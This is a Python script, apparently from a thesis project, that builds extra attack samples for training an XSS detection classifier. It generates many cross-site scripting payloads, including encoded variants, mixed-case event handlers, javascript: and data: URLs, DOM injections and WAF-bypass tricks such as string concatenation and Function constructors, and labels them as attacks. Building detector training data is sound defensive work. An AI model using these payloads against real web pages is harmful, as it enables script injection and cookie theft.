#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
XSS训练数据增强脚本
==================
将变异攻击样本加入训练数据，提升模型泛化能力

功能：
1. 加载原始训练数据
2. 生成多种类型的变异攻击样本
3. 合并并保存增强后的数据集
"""

import pandas as pd
import numpy as np
import base64
import urllib.parse
import random
import os


class XSSDataAugmenter:
    """XSS数据增强器"""
    
    def __init__(self):
        # 基础攻击模板
        self.base_payloads = [
            '<script>alert(1)</script>',
            '<script>alert(document.cookie)</script>',
            '<img src=x onerror=alert(1)>',
            '<svg onload=alert(1)>',
            '<body onload=alert(1)>',
            '<iframe src="javascript:alert(1)">',
            '<input onfocus=alert(1) autofocus>',
            '<marquee onstart=alert(1)>',
            '<video src=x onerror=alert(1)>',
            '<audio src=x onerror=alert(1)>',
        ]
        
        # 执行函数
        self.exec_funcs = [
            'alert(1)', 'alert(document.cookie)', 'alert(document.domain)',
            'prompt(1)', 'confirm(1)', 'console.log(1)', 'print()'
        ]
        
        # HTML标签
        self.tags = ['script', 'img', 'svg', 'body', 'iframe', 'input', 
                     'video', 'audio', 'div', 'a', 'button', 'form']
        
        # 事件处理器
        self.events = ['onerror', 'onload', 'onclick', 'onfocus', 'onmouseover',
                       'onmouseenter', 'ondblclick', 'onkeyup', 'onchange']
    
    # ==================== 编码变异 ====================
    
    def base64_encode(self, payload):
        """Base64编码变异"""
        encoded = base64.b64encode(payload.encode()).decode()
        variants = [
            f'<body onload="eval(atob(\'{encoded}\'))">',
            f'<img src=x onerror="eval(atob(\'{encoded}\'))">',
            f'<svg onload="eval(atob(\'{encoded}\'))">',
            f'<a href="data:text/html;base64,{encoded}">click</a>',
            f'<iframe src="data:text/html;base64,{encoded}">',
        ]
        return variants
    
    def hex_encode(self, text):
        """十六进制编码"""
        hex_str = ''.join([f'\\x{ord(c):02x}' for c in text])
        return hex_str
    
    def unicode_encode(self, text):
        """Unicode编码"""
        uni_str = ''.join([f'\\u{ord(c):04x}' for c in text])
        return uni_str
    
    def html_entity_encode(self, text):
        """HTML实体编码"""
        return ''.join([f'&#{ord(c)};' for c in text])
    
    def url_encode(self, text):
        """URL编码"""
        return urllib.parse.quote(text, safe='')
    
    def generate_encoded_payloads(self):
        """生成各种编码变异"""
        payloads = []
        
        for base in self.base_payloads[:5]:
            # Base64
            payloads.extend(self.base64_encode(base))
            
            # Hex编码
            hex_alert = self.hex_encode('alert(1)')
            payloads.append(f'<img src=x onerror="eval(\'{hex_alert}\')">')
            payloads.append(f'<svg onload="eval(\'{hex_alert}\')">')
            
            # Unicode编码
            uni_alert = self.unicode_encode('alert(1)')
            payloads.append(f'<img src=x onerror="{uni_alert}">')
            payloads.append(f'<svg onload="{uni_alert}">')
            
            # HTML实体
            html_js = self.html_entity_encode('javascript:alert(1)')
            payloads.append(f'<a href="{html_js}">click</a>')
            
            # URL编码
            url_payload = self.url_encode(base)
            payloads.append(url_payload)
        
        return payloads
    
    # ==================== 标签变异 ====================
    
    def generate_tag_variants(self):
        """生成标签变异"""
        payloads = []
        
        for func in self.exec_funcs[:3]:
            for event in self.events[:5]:
                # 标准标签
                payloads.append(f'<img src=x {event}={func}>')
                payloads.append(f'<svg {event}={func}>')
                payloads.append(f'<body {event}={func}>')
                
                # 自定义标签
                payloads.append(f'<xss {event}="{func}">test</xss>')
                payloads.append(f'<x {event}="{func}">test</x>')
                
                # 大小写混合
                tag = random.choice(['IMG', 'SVG', 'BODY', 'ImG', 'sVg'])
                evt = ''.join([c.upper() if i%2 else c for i,c in enumerate(event)])
                payloads.append(f'<{tag} src=x {evt}={func}>')
        
        # SVG内部标签
        payloads.extend([
            '<svg><animate onbegin="alert(1)">',
            '<svg><set onbegin="alert(1)">',
            '<svg><animatetransform onbegin="alert(1)">',
        ])
        
        return payloads
    
    # ==================== 格式变异 ====================
    
    def generate_format_variants(self):
        """生成格式变异（空格、换行、注释等）"""
        payloads = []
        
        base_funcs = ['alert(1)', 'alert(document.cookie)']
        
        for func in base_funcs:
            # 空格变异
            payloads.append(f'<img  src=x  onerror={func}>')
            payloads.append(f'<img\tsrc=x\tonerror={func}>')
            payloads.append(f'<img\nsrc=x\nonerror={func}>')
            payloads.append(f'<img/src=x/onerror={func}>')
            
            # 注释绕过
            payloads.append(f'<script>/**/alert(1)/**/</script>')
            payloads.append(f'<script>al/*comment*/ert(1)</script>')
            payloads.append(f'<img src=x onerror=/**/alert(1)/**/>')
            
            # 未闭合标签
            payloads.append(f'<script>{func}')
            payloads.append(f'<img src=x onerror={func}')
        
        return payloads
    
    # ==================== WAF绕过变异 ====================
    
    def generate_waf_bypass(self):
        """生成WAF绕过变异"""
        payloads = []
        
        # 字符串拼接
        payloads.extend([
            '<script>eval("al"+"ert(1)")</script>',
            '<script>window["al"+"ert"](1)</script>',
            '<script>this["al"+"ert"](1)</script>',
            '<script>self["al"+"ert"](1)</script>',
            '<script>top["al"+"ert"](1)</script>',
            '<img src=x onerror="window[\'alert\'](1)">',
        ])
        
        # 函数构造器
        payloads.extend([
            '<script>Function("alert(1)")()</script>',
            '<script>new Function("alert(1)")()</script>',
            '<script>[].constructor.constructor("alert(1)")()</script>',
        ])
        
        # setTimeout/setInterval
        payloads.extend([
            '<script>setTimeout("alert(1)",0)</script>',
            '<script>setInterval("alert(1)",0)</script>',
            '<img src=x onerror="setTimeout(alert,0,1)">',
        ])
        
        # 模板字符串
        payloads.extend([
            '<script>alert`1`</script>',
            '<img src=x onerror="alert`1`">',
        ])
        
        # 数组方法
        payloads.extend([
            '<script>[1].find(alert)</script>',
            '<script>[1].map(alert)</script>',
            '<script>[1].filter(alert)</script>',
        ])
        
        # throw异常
        payloads.extend([
            '<script>onerror=alert;throw 1</script>',
        ])
        
        return payloads
    
    # ==================== 协议变异 ====================
    
    def generate_protocol_variants(self):
        """生成协议变异"""
        payloads = []
        
        # javascript协议
        payloads.extend([
            '<a href="javascript:alert(1)">click</a>',
            '<a href="javascript://%0Aalert(1)">click</a>',
            '<a href="  javascript:alert(1)">click</a>',
            '<a href="jAvAsCrIpT:alert(1)">click</a>',
        ])
        
        # data协议
        payloads.extend([
            '<a href="data:text/html,<script>alert(1)</script>">click</a>',
            '<object data="data:text/html,<script>alert(1)</script>">',
        ])
        
        return payloads
    
    # ==================== DOM XSS变异 ====================
    
    def generate_dom_variants(self):
        """生成DOM XSS变异"""
        payloads = []
        
        payloads.extend([
            '<script>location="javascript:alert(1)"</script>',
            '<script>location.href="javascript:alert(1)"</script>',
            '<script>document.write("<img src=x onerror=alert(1)>")</script>',
            '<script>document.body.innerHTML="<svg onload=alert(1)>"</script>',
        ])
        
        return payloads
    
    # ==================== 生成所有增强数据 ====================
    
    def generate_all_augmented_data(self):
        """生成所有增强数据"""
        all_payloads = []
        
        # 收集所有变异
        all_payloads.extend(self.generate_encoded_payloads())
        all_payloads.extend(self.generate_tag_variants())
        all_payloads.extend(self.generate_format_variants())
        all_payloads.extend(self.generate_waf_bypass())
        all_payloads.extend(self.generate_protocol_variants())
        all_payloads.extend(self.generate_dom_variants())
        
        # 去重
        all_payloads = list(set(all_payloads))
        
        print(f"生成变异攻击样本: {len(all_payloads)} 条")
        
        return all_payloads
    
    def augment_training_data(self, train_path, output_path):
        """增强训练数据"""
        print(f"\n📂 加载原始训练数据: {train_path}")
        
        # 加载原始数据
        train_df = pd.read_csv(train_path)
        original_count = len(train_df)
        original_attacks = (train_df['label'] == 1).sum()
        original_benign = (train_df['label'] == 0).sum()
        
        print(f"   原始样本数: {original_count}")
        print(f"   攻击样本: {original_attacks}")
        print(f"   正常样本: {original_benign}")
        
        # 生成增强数据
        print(f"\n🔧 生成变异攻击样本...")
        augmented_payloads = self.generate_all_augmented_data()
        
        # 创建增强数据DataFrame
        augmented_df = pd.DataFrame({
            'payload': augmented_payloads,
            'label': [1] * len(augmented_payloads)  # 全部是攻击
        })
        
        # 合并数据
        combined_df = pd.concat([train_df, augmented_df], ignore_index=True)
        
        # 打乱顺序
        combined_df = combined_df.sample(frac=1, random_state=42).reset_index(drop=True)
        
        # 去重
        combined_df = combined_df.drop_duplicates(subset=['payload'])
        
        # 保存
        combined_df.to_csv(output_path, index=False)
        
        final_count = len(combined_df)
        final_attacks = (combined_df['label'] == 1).sum()
        final_benign = (combined_df['label'] == 0).sum()
        
        print(f"\n✅ 数据增强完成!")
        print(f"   保存路径: {output_path}")
        print(f"\n📊 增强前后对比:")
        print(f"   {'指标':<15} {'增强前':>10} {'增强后':>10} {'增加':>10}")
        print(f"   {'-'*50}")
        print(f"   {'总样本数':<15} {original_count:>10} {final_count:>10} {final_count-original_count:>+10}")
        print(f"   {'攻击样本':<15} {original_attacks:>10} {final_attacks:>10} {final_attacks-original_attacks:>+10}")
        print(f"   {'正常样本':<15} {original_benign:>10} {final_benign:>10} {final_benign-original_benign:>+10}")
        
        return output_path


def main():
    print("=" * 60)
    print("🚀 XSS训练数据增强工具")
    print("=" * 60)
    
    # 查找训练数据
    train_paths = [
        'data/train_v2.csv',
        '../data/train_v2.csv',
        r'E:\lunwen_python\data\train_v2.csv'
    ]
    
    train_path = None
    for path in train_paths:
        if os.path.exists(path):
            train_path = path
            break
    
    if train_path is None:
        print("❌ 未找到训练数据文件")
        print("请确保 train_v2.csv 在以下路径之一:")
        for p in train_paths:
            print(f"   - {p}")
        return
    
    # 输出路径
    output_dir = os.path.dirname(train_path)
    output_path = os.path.join(output_dir, 'train_augmented.csv')
    
    # 执行增强
    augmenter = XSSDataAugmenter()
    augmenter.augment_training_data(train_path, output_path)
    
    print("\n" + "=" * 60)
    print("📋 下一步操作:")
    print("=" * 60)
    print("1. 修改训练脚本中的数据路径:")
    print(f"   train_path = '{output_path}'")
    print("\n2. 重新训练模型:")
    print("   python llm_fusion_train.py")
    print("\n3. 再次运行验证:")
    print("   python run_validation_exact.py")
    print("=" * 60)


if __name__ == '__main__':
    main()
